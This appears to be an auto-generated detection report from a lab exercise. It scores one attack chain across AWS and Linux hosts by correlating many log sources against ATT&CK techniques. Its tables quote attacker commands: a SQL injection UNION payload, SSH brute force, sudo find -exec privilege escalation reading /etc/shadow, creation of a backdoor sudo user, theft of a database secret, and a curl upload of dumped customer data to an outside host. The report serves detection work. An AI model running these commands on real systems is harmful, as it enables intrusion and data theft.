# Chain 1 (attack-001): score 53.3

- **When:** 2026-12-17 02:55:52 to 03:30:14 UTC
- **Hosts:** aws, lab-app, lab-data, lab-nat, lab-wazuh
- **Who:** lab-app/deploy, lab-app/root, lab-app/sysupdate, lab-data/db:app_user, lab-data/db:postgres, lab-data/root, role:lab-server, role:lab-wazuh, role:stratus-red-team-ec2-get-pwd-e80bcb4b-role, sso:alice
- **Attack stages:** initial-access → execution → persistence → privilege-escalation → defense-evasion → defense-impairment → credential-access → discovery → lateral-movement → collection → command-and-control → exfiltration
- **ATT&CK techniques:** T1021.004, T1041, T1055, T1068, T1078, T1082, T1098.003, T1110, T1110.001, T1136, T1136.001, T1136.003, T1190, T1203, T1213, T1537, T1548.003, T1552, T1552.005, T1555.006, T1571, T1580, T1685.002
- **Sources that agree:** auditd, auth, cloudtrail, guardduty, other, postgres, vpcflow, web, zeek
- **Score:** 53.3 = stages 24.0 + sources 13.5 + rarity 11.3 + alert 4.5
- **Signals:** 2084 events in 1422 groups

## Key events

| Time (UTC) | Host | Source | What | Detail | Stage | Rule | Why flagged |
|---|---|---|---|---|---|---|---|
| 02:56:21 | lab-data | auditd | exec:uname | uname -p | discovery |  | seen 6x in 4h of baseline |
| 02:56:50 | lab-app | auditd | exec:ss | ss | discovery |  | seen 12x in 4h of baseline |
| 02:57:31 | aws | cloudtrail | aws:PutBucketPolicy | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | exfiltration | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 02:57:31 | aws | cloudtrail | aws:PutBucketPolicy | bucketName=stratus-red-team-ct-stop-b5083aa6-bucket | exfiltration | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 02:57:35 | aws | cloudtrail | aws:StopLogging ×2 | name=stratus-red-team-ct-stop-b5083aa6-trail | defense-impairment | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 02:59:08 | aws | cloudtrail | aws:CreateUser ×2 | userName=malicious-iam-user | persistence | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 02:59:08 | aws | cloudtrail | aws:AttachUserPolicy ×2 | userName=malicious-iam-user policyArn=arn:aws:iam::aws:policy/AdministratorAccess | privilege-escalation | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 02:59:09 | aws | cloudtrail | aws:CreateAccessKey ×2 | userName=malicious-iam-user | persistence | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 03:00:04 | lab-app | auditd | audit_anom_promiscuous:? |  |  | 80710 (L10) | alert 80710 level 10; never seen in baseline |
| 03:00:50 | aws | cloudtrail | aws:PutBucketPolicy ×2 | bucketName=stratus-red-team-bdbp-559b7eb4 | exfiltration | 80202 (L3) | rare alert 80202 level 3; never seen in baseline |
| 03:02:39 | aws | cloudtrail | aws:GetPasswordData (Client.UnauthorizedOperation) | instanceId=i-0lep16yk8w6my3dk | credential-access |  | never seen in baseline |
| 03:02:40 | aws | cloudtrail | aws:GetPasswordData (Client.UnauthorizedOperation) ×29 | instanceId=i-whvvt1ue65klfrgr | credential-access |  | never seen in baseline |
| 03:04:18 | lab-app | cloudtrail | aws:ListBuckets (AccessDenied) | s3 | discovery |  | never seen in baseline |
| 03:04:19 | lab-app | cloudtrail | aws:GetAccountSummary (AccessDenied) | iam | discovery |  | never seen in baseline |
| 03:04:20 | lab-app | cloudtrail | aws:ListRoles (AccessDenied) | iam | discovery |  | never seen in baseline |
| 03:04:21 | lab-app | cloudtrail | aws:ListUsers (AccessDenied) ×2 | iam | discovery | 80250 (L5) | rare alert 80250 level 5; never seen in baseline |
| 03:04:22 | lab-app | cloudtrail | aws:GetAccountAuthorizationDetails (AccessDenied) | iam | discovery |  | never seen in baseline |
| 03:04:23 | lab-app | cloudtrail | aws:DescribeSnapshots (Client.UnauthorizedOperation) | ec2 | discovery |  | never seen in baseline |
| 03:04:24 | lab-app | cloudtrail | aws:DescribeTrails (AccessDenied) | cloudtrail | discovery |  | never seen in baseline |
| 03:04:25 | lab-app | cloudtrail | aws:ListDetectors (AccessDenied) | guardduty | discovery |  | never seen in baseline |
| 03:06:20 | lab-app | cloudtrail | aws:DescribeInstances (Client.UnauthorizedOperation) | ec2 | discovery |  | never seen in baseline |
| 03:06:38 | lab-app | auth | useradd | Dec 17 03:06:38 ip-10-20-10-16 useradd[4331]: new group: name=deploy, GID=1001 | persistence | 5901 (L8) | alert 5901 level 8 |
| 03:06:38 | lab-app | auth | useradd ×2 | dstuser=deploy uid=1001 gid=1001 home=/home/deploy shell=/bin/bash, | persistence | 5902 (L8) | alert 5902 level 8 |
| 03:06:38 | lab-app | auditd | audit_add_group:useradd" |  | persistence |  | never seen in baseline |
| 03:06:38 | lab-app | auditd | audit_add_user:useradd" ×2 |  | persistence |  | never seen in baseline |
| 03:07:09 | lab-data | other | dpkg-decoder ×75 | 2026-12-17 03:07:08 status half-configured libpixman-1-0:amd64 0.42.2-1build1 |  | 2904 (L7) | alert 2904 level 7 |
| 03:07:11 | lab-data | other | dpkg-decoder ×16 | 2026-12-17 03:07:11 status installed man-db:amd64 2.12.0-4build2 |  | 2902 (L7) | alert 2902 level 7 |
| 03:09:21 | lab-app | web | http:GET ×5 | /rest/products/search?q=%27 -> 200 | defense-evasion, privilege-escalation, initial-access | 31164 (L6) | rare alert 31164 level 6; never seen in baseline |
| 03:10:01 | lab-app | web | http:GET ×2 | /rest/products/search?q=qwert%27%29%29+UNION+SELECT+id%2cemail%2cpassword%2c%274%27%2c%275%27%2c%276%27%2c%277%27%2c%278 | initial-access | 31103 (L7) | alert 31103 level 7; never seen in baseline |
| 03:11:02 | lab-app | auth | pam:sshd:authentication_failure ×8 | Dec 17 03:11:02 ip-10-20-10-16 sshd[4505]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | credential-access | 5503 (L5) | rare alert 5503 level 5 |
| 03:11:04 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:06 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39918 ssh2 | credential-access | 5763 (L10) | alert 5763 level 10 |
| 03:11:09 | lab-app | auth | ssh:failed ×5 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:13 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39932 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:17 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:19 | lab-app | auth | ssh:failed ×2 | Failed password for deploy from 10.20.20.138 port 39894 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39894 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed ×2 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39932 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39918 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed | Disconnecting authenticating user deploy 10.20.20.138 port 39918: Too many authentication failures [preauth] | credential-access | 2501 (L5) | rare alert 2501 level 5 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39896 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed ×4 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39894 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed ×2 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39932 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed ×3 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39918 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed | Disconnecting authenticating user deploy 10.20.20.138 port 39918: Too many authentication failures [preauth] | credential-access | 2501 (L5) | rare alert 2501 level 5 |
| 03:11:19 | lab-app | auth | ssh:error:_maximum_authentication_ | error: maximum authentication attempts exceeded for deploy from 10.20.20.138 port 39896 ssh2 [preauth] | credential-access | 5758 (L8) | alert 5758 level 8 |
| 03:11:19 | lab-app | auth | ssh:failed ×4 | PAM 5 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 03:11:49 | lab-app | auth | pam:sshd:authentication_failure ×4 | Dec 17 03:11:49 ip-10-20-10-16 sshd[4521]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ru | credential-access | 5551 (L10) | alert 5551 level 10 |
| 03:11:51 | lab-app | auth | ssh:failed ×4 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:53 | lab-app | auth | ssh:failed ×3 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:54 | lab-app | auth | ssh:failed ×2 | Failed password for deploy from 10.20.20.138 port 45552 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:57 | lab-app | auth | ssh:failed ×5 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:11:59 | lab-app | auth | ssh:failed ×8 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:12:00 | lab-app | auth | ssh:accepted ×2 | Accepted password for deploy from 10.20.20.138 port 45538 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 03:12:00 | lab-app | auth | pam:sshd:session_opened | Dec 17 03:12:00 ip-10-20-10-16 sshd[4520]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:12:00 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 03:12:00 ip-10-20-10-16 (systemd)[4528]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:12:00 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:12:01 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:12:02 | lab-app | auth | ssh:failed ×6 | Failed password for deploy from 10.20.20.138 port 45534 ssh2 | credential-access, lateral-movement | 5760 (L5) | rare alert 5760 level 5 |
| 03:12:04 | lab-app | auth | ssh:failed ×4 | PAM 4 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=10.20.20.138  user=deploy | credential-access | 2502 (L10) | alert 2502 level 10 |
| 03:12:30 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 36420 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 03:12:30 | lab-app | auth | pam:sshd:session_opened | Dec 17 03:12:30 ip-10-20-10-16 sshd[4677]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:12:30 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 03:12:30 ip-10-20-10-16 (systemd)[4681]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:12:30 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | exec:id | id | discovery |  | never seen in baseline |
| 03:12:30 | lab-app | auditd | exec:uname | uname -a | discovery |  | never seen in baseline |
| 03:12:40 | aws | guardduty | guardduty:Stealth:IAMUser/CloudTrailLoggingDisabled | severity 2 | defense-impairment | 1002 (L2) | GuardDuty finding |
| 03:13:01 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 46016 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 03:13:01 | lab-app | auth | pam:sshd:session_opened | Dec 17 03:13:01 ip-10-20-10-16 sshd[4754]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:13:01 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 03:13:01 ip-10-20-10-16 (systemd)[4758]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:13:01 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 03:13:02 | lab-app | auth | pam:sudo:session_opened | Dec 17 03:13:02 ip-10-20-10-16 sudo[4825]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:13:02 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c 'id; cat /etc/shadow \| wc -l' ; | privilege-escalation, defense-evasion | 5403 (L4) | rare alert 5403 level 4 |
| 03:13:02 | lab-app | auth | pam:sudo:session_opened | Dec 17 03:13:02 ip-10-20-10-16 sudo[4825]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:13:02 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c 'id; cat /etc/shadow \| wc -l' ; | privilege-escalation, defense-evasion | 5403 (L4) | rare alert 5403 level 4 |
| 03:13:02 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:13:02 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:13:02 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:13:02 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:13:02 | lab-app | auditd | exec:id | id | discovery |  | never seen in baseline |
| 03:13:32 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 53244 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 03:13:32 | lab-app | auth | pam:sshd:session_opened | Dec 17 03:13:32 ip-10-20-10-16 sshd[4838]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:13:32 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 03:13:32 ip-10-20-10-16 (systemd)[4842]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:13:32 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  useradd -m -s /bin/bash sysupdate && usermod -aG sudo sysupdate#01 | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 03:13:32 | lab-app | auth | pam:sudo:session_opened | Dec 17 03:13:32 ip-10-20-10-16 sudo[4900]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:13:32 | lab-app | auth | useradd ×2 | Dec 17 03:13:32 ip-10-20-10-16 useradd[4903]: new group: name=sysupdate, GID=1002 | privilege-escalation, persistence, execution | 40501 (L15) | alert 40501 level 15 |
| 03:13:32 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | exec:useradd | useradd -m -s /bin/bash sysupdate | persistence |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | audit_syscall:useradd ×2 | useradd | persistence |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | audit_add_group:useradd" |  | persistence |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | audit_syscall:useradd | useradd | persistence |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | audit_add_user:useradd" |  | persistence |  | never seen in baseline |
| 03:13:32 | lab-app | auditd | audit_syscall:useradd ×3 | useradd | persistence |  | never seen in baseline |
| 03:13:33 | lab-app | auth | usermod ×2 | dstuser=sysupdate group=sudo | persistence | 2947 (L5) | rare alert 2947 level 5 |
| 03:13:33 | lab-app | auditd | exec:useradd ×7 | useradd | persistence |  | never seen in baseline |
| 03:13:33 | lab-app | auditd | audit_add_user:useradd" |  | persistence |  | never seen in baseline |
| 03:13:33 | lab-app | auditd | exec:usermod | usermod -aG sudo sysupdate | persistence |  | never seen in baseline |
| 03:13:33 | lab-app | auditd | audit_syscall:usermod ×3 | usermod | persistence |  | never seen in baseline |
| 03:13:33 | lab-app | auditd | audit_user_chauthtok:usermod" ×2 |  | persistence |  | never seen in baseline |
| 03:13:33 | lab-app | auditd | audit_syscall:usermod | usermod | persistence |  | never seen in baseline |
| 03:13:33 | lab-app | auditd | exec:usermod ×6 | usermod | persistence |  | never seen in baseline |
| 03:14:03 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 48948 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 03:14:03 | lab-app | auth | pam:sshd:session_opened | Dec 17 03:14:03 ip-10-20-10-16 sshd[4927]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:03 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 03:14:03 ip-10-20-10-16 (systemd)[4931]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:03 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  aws ssm get-parameter --region us-west-2 --name /lab/postgres/app- | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 03:14:03 | lab-app | auth | pam:sudo:session_opened | Dec 17 03:14:03 ip-10-20-10-16 sudo[4998]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:03 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 03:14:03 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:14:03 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:14:03 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:14:03 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:14:04 | lab-app | cloudtrail | aws:GetParameter | name=/lab/postgres/app-password | credential-access |  | never seen in baseline |
| 03:14:04 | lab-app | auditd | exec:aws ×5 | /snap/aws-cli/2312/bin/aws ssm get-parameter --region us-west-2 --name /lab/postgres/app-password --with-decryption | credential-access |  | never seen in baseline |
| 03:14:04 | lab-app | auditd | exec:uname | uname -rs | discovery |  | never seen in baseline |
| 03:14:35 | lab-data | postgres | db:statement | COPY  ( SELECT * FROM customers ) TO STDOUT CSV HEADER | collection |  | never seen in baseline |
| 03:14:35 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 54304 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 03:14:35 | lab-app | auth | pam:sshd:session_opened | Dec 17 03:14:35 ip-10-20-10-16 sshd[5048]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:35 | lab-app | auth | pam:systemd-user:session_opened | Dec 17 03:14:35 ip-10-20-10-16 (systemd)[5052]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:35 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  PGPASSWORD=$(cat /root/.p) PGSSLMODE=require psql -h 10.20.20.138  | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 03:14:35 | lab-app | auth | pam:sudo:session_opened | Dec 17 03:14:35 ip-10-20-10-16 sudo[5110]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:35 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:14:55 | lab-app | auth | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 38186 ssh2 | defense-evasion, persistence, privilege-escalation, initial-access, credential-access | 40112 (L12) | alert 40112 level 12 |
| 03:14:55 | lab-app | auth | pam:sshd:session_opened | Dec 17 03:14:55 ip-10-20-10-16 sshd[5124]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:55 | lab-app | auth | pam:systemd-user:session_opened ×2 | Dec 17 03:14:55 ip-10-20-10-16 (systemd)[5128]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:56 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:808 | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 03:14:56 | lab-app | auth | pam:sudo:session_opened | Dec 17 03:14:56 ip-10-20-10-16 sudo[5186]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:56 | lab-app | auth | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:808 | privilege-escalation, defense-evasion | 5402 (L3) | rare alert 5402 level 3 |
| 03:14:56 | lab-app | auth | pam:sudo:session_opened | Dec 17 03:14:56 ip-10-20-10-16 sudo[5186]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | defense-evasion, persistence, privilege-escalation, initial-access | 5501 (L3) | rare alert 5501 level 3 |
| 03:14:56 | lab-app | auditd | exec:uname ×3 | uname -o | discovery |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | exec:id | id -u | discovery |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | exec:find | find /etc/hostname -exec /bin/bash -c ; | privilege-escalation |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | exec:curl | curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:8080/upload | exfiltration |  | never seen in baseline |
| 03:14:56 | lab-app | zeek_conn | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | command-and-control |  | never seen in baseline |
| 03:15:15 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | command-and-control | 80401 (L3) | never seen in baseline |
| 03:15:15 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | command-and-control | 80401 (L3) | never seen in baseline |
| 03:15:23 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | command-and-control | 80401 (L3) | never seen in baseline |
| 03:15:23 | lab-data | vpcflow | flow:ACCEPT ×2 | 10.20.20.138:8080/6 (35729 bytes) | command-and-control | 80401 (L3) | never seen in baseline |
| 03:20:01 | lab-app | zeek_conn | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | command-and-control |  | never seen in baseline |
| 03:20:52 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (354 bytes) | command-and-control | 80401 (L3) | never seen in baseline |
| 03:20:52 | lab-data | vpcflow | flow:ACCEPT ×2 | 10.20.20.138:8080/6 (354 bytes) | command-and-control | 80401 (L3) | never seen in baseline |
| 03:21:00 | lab-data | vpcflow | flow:ACCEPT | 10.20.20.138:8080/6 (354 bytes) | command-and-control | 80401 (L3) | never seen in baseline |
| 03:22:20 | lab-app | guardduty | guardduty:UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS | severity 8 | credential-access | 1002 (L2) | GuardDuty finding |
| 03:30:01 | lab-app | zeek_conn | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | command-and-control |  | never seen in baseline |

## Full timeline

| Time (UTC) | Host | Source | Who | What | Detail | Why flagged |
|---|---|---|---|---|---|---|
| 02:55:52 | aws | cloudtrail | sso:alice | aws:DescribeImages | ec2 | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetInstanceUefiData (Client.InvalidInstanceID.Malformed) | ec2 | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetParameter | name=/aws/service/canonical/ubuntu/server/24.04/stable/current/amd64/hvm/ebs-gp3/ami-id | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetBucketPolicy | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetBucketAcl | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:GetBucketCors (NoSuchCORSConfiguration) | bucketName=lab-logs-123456789012-us-west-2 | never seen in baseline |
| 02:55:52 | aws | cloudtrail | sso:alice | aws:DescribeVpcs | ec2 | never seen in baseline |
